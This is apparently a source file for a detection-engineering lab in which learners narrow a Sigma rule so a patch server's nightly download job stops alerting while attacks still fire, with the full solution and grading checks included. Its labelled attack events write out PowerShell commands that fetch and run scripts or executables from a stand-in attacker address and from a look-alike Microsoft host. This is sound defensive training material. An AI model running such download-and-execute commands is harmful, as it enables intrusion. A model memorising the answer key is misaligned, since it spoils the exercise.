/**
 * Room "detection-rules-tuning", signature exercise (room review wave 2): tune a
 * noisy Sigma rule without losing the attack. The rule fires every night on a patch
 * server's scheduled download job at Brennan Logistics (a sister site of the room's
 * case). The learner edits the rule with one narrow filter (account AND host AND
 * download prefix), runs it on the test week, and the grader replays it on a held-back
 * set: a stolen service account on a workstation, another account on the patch server
 * and a look-alike download host must all still fire. Then a short justification.
 */
import type { MissionEvent, MissionTask } from "../types";

const P = String.raw;
const PS = P`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`;
const SCHED = P`C:\Windows\System32\svchost.exe`;
const MS = "https://download.microsoft.com/download/";

let n = 0;
function ev(id: string, label: "bad" | "good", w: { time: string; host: string; user: string; parent: string; cmd: string }, note?: string): MissionEvent {
  n += 1;
  return {
    id, label, note,
    fields: {
      EventID: 1,
      UtcTime: w.time,
      Computer: w.host,
      User: w.user,
      Image: PS,
      ParentImage: w.parent,
      CommandLine: w.cmd,
      ProcessId: 4100 + n * 37,
      IntegrityLevel: w.user.endsWith("svc-patch") ? "High" : "Medium",
    },
  };
}

const PATCH = "PATCH-SRV-02.brennan.local";
const job = (kb: string) => `powershell.exe -NoProfile -Command Invoke-WebRequest -Uri ${MS}${kb}/${kb}-x64.msu -OutFile D:\\PatchCache\\${kb}-x64.msu`;

const WEEK: MissionEvent[] = [
  ev("wk-01", "good", { time: "2026-03-02 02:14:33.118", host: PATCH, user: P`BRENNAN\svc-patch`, parent: SCHED, cmd: job("kb5048661") }, "Nightly patch job, Monday"),
  ev("wk-02", "good", { time: "2026-03-03 02:14:31.902", host: PATCH, user: P`BRENNAN\svc-patch`, parent: SCHED, cmd: job("kb5048685") }, "Nightly patch job, Tuesday"),
  ev("wk-03", "good", { time: "2026-03-04 02:14:35.447", host: PATCH, user: P`BRENNAN\svc-patch`, parent: SCHED, cmd: job("kb5049981") }, "Nightly patch job, Wednesday"),
  ev("wk-04", "good", { time: "2026-03-04 10:41:09.663", host: "DEV-WS-07.brennan.local", user: P`BRENNAN\a.novak`, parent: P`C:\Program Files\Microsoft Visual Studio\2022\Professional\MSBuild\Current\Bin\MSBuild.exe`, cmd: P`powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\src\routing-api\build\fetch-deps.ps1 -Feed https://pkgs.brennan.example/nuget/v3/index.json` }, "Developer build fetching packages from the internal feed"),
  ev("wk-05", "bad", { time: "2026-03-05 14:22:51.730", host: "FIN-WS-12.brennan.local", user: P`BRENNAN\j.ruiz`, parent: P`C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`, cmd: P`powershell.exe -w hidden -c iwr http://198.51.100.61/u/a.ps1 -OutFile $env:TEMP\a.ps1; & $env:TEMP\a.ps1` }, "Word starts a hidden download of a script"),
  ev("wk-06", "good", { time: "2026-03-05 02:14:32.015", host: PATCH, user: P`BRENNAN\svc-patch`, parent: SCHED, cmd: job("kb5050009") }, "Nightly patch job, Thursday"),
  ev("wk-07", "good", { time: "2026-03-05 16:03:44.280", host: "IT-WS-03.brennan.local", user: P`BRENNAN\m.kovac`, parent: P`C:\Windows\explorer.exe`, cmd: P`powershell.exe Get-Service -Name BITS, wuauserv | Format-Table -AutoSize` }, "Admin checks two services: no download"),
];

const HIDDEN: MissionEvent[] = [
  ev("h-01", "good", { time: "2026-03-06 02:14:30.556", host: PATCH, user: P`BRENNAN\svc-patch`, parent: SCHED, cmd: job("kb5050021") }, "Nightly patch job, Friday"),
  ev("h-02", "good", { time: "2026-03-07 02:14:34.981", host: PATCH, user: P`BRENNAN\svc-patch`, parent: SCHED, cmd: job("kb5050048") }, "Nightly patch job, Saturday"),
  ev("h-03", "good", { time: "2026-03-08 02:14:33.640", host: PATCH, user: P`BRENNAN\svc-patch`, parent: SCHED, cmd: job("kb5050094") }, "Nightly patch job, Sunday"),
  ev("h-04", "bad", { time: "2026-03-08 21:47:12.004", host: "FIN-WS-12.brennan.local", user: P`BRENNAN\svc-patch`, parent: P`C:\Windows\System32\cmd.exe`, cmd: P`powershell.exe -nop -c Invoke-WebRequest -Uri http://198.51.100.61/u/b.ps1 -OutFile C:\Users\Public\b.ps1` }, "The patch account's password used on a finance workstation"),
  ev("h-05", "bad", { time: "2026-03-08 22:03:40.517", host: PATCH, user: P`BRENNAN\adm-tmp01`, parent: P`C:\Windows\System32\cmd.exe`, cmd: P`powershell.exe -nop -c (New-Object Net.WebClient).DownloadFile('http://198.51.100.61/u/c.exe','D:\PatchCache\c.exe')` }, "Another account on the patch server, downloading from the attacker's address"),
  ev("h-06", "bad", { time: "2026-03-08 22:09:18.226", host: PATCH, user: P`BRENNAN\svc-patch`, parent: P`C:\Windows\System32\cmd.exe`, cmd: P`powershell.exe -nop -c Invoke-WebRequest -Uri https://download.microsoft.com.cdn-files.example/kb5050112.msu -OutFile D:\PatchCache\kb5050112.msu` }, "The patch account on the patch server, from a host name that only starts like Microsoft's"),
];

const STARTER = P`title: Suspicious PowerShell Download
id: 4b2f8c1e-7d3a-4e95-9a61-0c5e2b8d7f14
status: test
description: PowerShell runs a download command.
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    Image|endswith: '\powershell.exe'
  selection_dl:
    CommandLine|contains:
      - 'Invoke-WebRequest'
      - 'iwr '
      - 'DownloadFile'
      - 'DownloadString'
      - 'Start-BitsTransfer'
  condition: selection_img and selection_dl
level: high
`;

const SOLUTION = P`title: Suspicious PowerShell Download
id: 4b2f8c1e-7d3a-4e95-9a61-0c5e2b8d7f14
status: test
description: PowerShell runs a download command. The patch server's nightly job is filtered by account, host and download prefix together.
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    Image|endswith: '\powershell.exe'
  selection_dl:
    CommandLine|contains:
      - 'Invoke-WebRequest'
      - 'iwr '
      - 'DownloadFile'
      - 'DownloadString'
      - 'Start-BitsTransfer'
  filter_patch_job:
    User: 'BRENNAN\svc-patch'
    Computer: 'PATCH-SRV-02.brennan.local'
    CommandLine|contains: '-Uri https://download.microsoft.com/download/'
  condition: selection_img and selection_dl and not filter_patch_job
falsepositives:
  - Developer build scripts that fetch packages (DEV-WS-07); accepted while the build team moves the fetch to the package proxy
level: high
`;

export const DET_RULES_TUNE: MissionTask = {
  type: "mission",
  id: "det-rules-tune",
  heading: "Tune the Noisy Rule Without Losing the Attack",
  mentor: "Ilse Brandt, Detection Engineer",
  story: "Brennan Logistics, a sister site, runs the same 'Suspicious PowerShell Download' rule, and it pages someone at 02:14 every night for the patch server's job. Last week a real download from a finance PC came in the same queue and sat for four hours. \"Tune it the way the reading says: one exception, as narrow as the job's own fingerprint. Account, host and where it downloads from, all three together. If any one of them is enough, an attacker only has to borrow that one.\"",
  objective: "Add one narrow filter that silences the nightly patch job and keeps every attack, within a budget of one false hit.",
  events: WEEK,
  steps: [
    {
      kind: "rule", id: "tune", xp: 70, language: "sigma", fpBudget: 1,
      prompt: "1. **Run** the starter rule on the test week and read which clean events it matches.\n2. Add a **filter** block for the patch job: the account, the host and the download prefix, all in one block, so all three must match together.\n3. Add `and not` your filter to the **condition**, then run it again.\n4. **Check.** The grader also runs your rule on a held-back set with more nights of the job and more attacks. Every malicious event must match; **one** false hit is allowed in all.",
      starter: STARTER,
      hidden: { events: HIDDEN },
      hint: "Fields listed in the same block must ALL match. That is how you write 'this account AND this host AND this download'.",
      where: "A filter block with User, Computer and CommandLine|contains, each copied from the patch job's events. For the download, include the scheme, the host name and the slash after it, so a host name that only begins the same way does not pass. Then: `condition: selection_img and selection_dl and not filter_patch_job`.",
      worked: "```yaml\n" + SOLUTION + "```\nThe filter needs svc-patch AND PATCH-SRV-02 AND a download from `https://download.microsoft.com/download/`. The held-back attacks each borrow only part of that fingerprint: the patch account on a finance PC, another account on the patch server, and the patch account fetching from `download.microsoft.com.cdn-files.example`, which a filter without the trailing slash would have let through. The developer build stays as the one accepted false hit.",
      debrief: "An exception is a hole in the rule, so it should be exactly the size of the job: the account, the host and the destination together. Filtering the account alone hides a stolen password used anywhere; the host alone hides anyone else on that server; the domain without its boundary hides a look-alike name.",
      solution: { source: SOLUTION },
    },
    {
      kind: "report", id: "why", xp: 30,
      prompt: "Write the tuning note that goes with the change, so the next engineer knows what the exception allows and why it is safe.",
      slots: [
        {
          id: "filter", label: "1. What the exception lets through", maxWords: 50, placeholder: "The job, and the conditions that must all match",
          checks: [
            { label: "Names the account", anyOf: ["svc-patch"] },
            { label: "Names the host", anyOf: ["PATCH-SRV-02"] },
            { label: "Names the download source", anyOf: ["download.microsoft.com"] },
          ],
        },
        {
          id: "safe", label: "2. Why it is safe", maxWords: 50, placeholder: "What still fires",
          checks: [
            { label: "Says all conditions must match together", anyOf: ["all three", "together", "combination", "only when", "each of", "every one"] },
            { label: "Says what still fires (the account elsewhere, another account, another source)", anyOf: ["elsewhere", "other host", "another host", "other account", "another account", "workstation", "other source", "look-alike", "lookalike", "still fire", "still alert"] },
          ],
          forbidden: [{ pattern: "re:\\b(disable|turn off|delete)\\b[^.]{0,20}\\brule\\b", say: "The rule caught a real download last week. Tuning narrows it; it does not switch it off." }],
        },
        {
          id: "accepted", label: "3. The false hit you accept, and the owner", maxWords: 40, placeholder: "Which event, why accepted, who fixes it",
          checks: [
            { label: "Names the developer build", anyOf: ["DEV-WS-07", "a.novak", "build", "fetch-deps", "developer"] },
            { label: "Names an owner or a follow-up", anyOf: ["owner", "build team", "developer", "a.novak", "ticket", "review", "follow", "until"] },
          ],
        },
      ],
      solution: {
        slots: {
          filter: "The nightly job only: BRENNAN\\svc-patch on PATCH-SRV-02 downloading from https://download.microsoft.com/download/.",
          safe: "All three must match together, so the account used on another host, another account on the patch server, or a look-alike host name still fire.",
          accepted: "The developer build on DEV-WS-07 (a.novak, fetch-deps.ps1) stays as one accepted hit; the build team owns moving it to the package proxy, review in 30 days.",
        },
      },
      hint: "Three short answers: the job's fingerprint, what an attacker would still trip, and the one alert you chose to keep.",
      where: "Read your own filter block back: each line is one condition. The accepted hit is the clean event your rule still matches.",
      worked: "1. The nightly job only: BRENNAN\\svc-patch on PATCH-SRV-02 downloading from https://download.microsoft.com/download/.\n2. All three must match; the patch account elsewhere, another account on the server, or a look-alike host still fire.\n3. The developer build on DEV-WS-07 is accepted as the one false hit; the build team owns moving it behind the package proxy.",
      debrief: "A tuning change without a note becomes a mystery hole a year later. The note says what the exception allows, why it is narrow, and who owns the noise that remains.",
    },
  ],
};
